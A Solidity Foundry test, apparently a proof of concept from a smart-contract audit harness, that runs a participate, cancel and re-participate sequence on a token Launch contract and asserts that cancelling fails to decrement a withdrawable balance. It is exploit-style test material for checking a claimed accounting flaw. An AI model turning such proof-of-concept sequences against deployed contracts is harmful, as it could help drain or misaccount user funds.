// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L04_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();
        _attacker(user1);
        _runCancelLifecycle();

        // Claimed harmful outcome: cancelParticipation should have decremented the
        // withdrawable balance via _withdrawableAmountByCurrency.set, but it never
        // touches that map at all. Assert the (non-existent) decrement.
        assertEq(
            launch.getWithdrawableAmountByCurrency(address(currency)),
            1000 * 10 ** launch.tokenDecimals(),
            "withdrawable amount not decremented on cancel"
        );
    }

    function _runCancelLifecycle() private {
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();

        CancelParticipationRequest memory creq = _createCancelParticipationRequest();
        bytes memory csig = _signRequest(abi.encode(creq));
        vm.startPrank(user1);
        launch.cancelParticipation(creq, csig);
        vm.stopPrank();

        // Re-participate in the same currency with a fresh participation id to
        // exercise the userTokens key re-insertion path.
        ParticipationRequest memory req2 = _createParticipationRequest();
        req2.launchParticipationId = keccak256("reparticipation");
        bytes memory sig2 = _signRequest(abi.encode(req2));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req2, sig2);
        vm.stopPrank();
    }
}
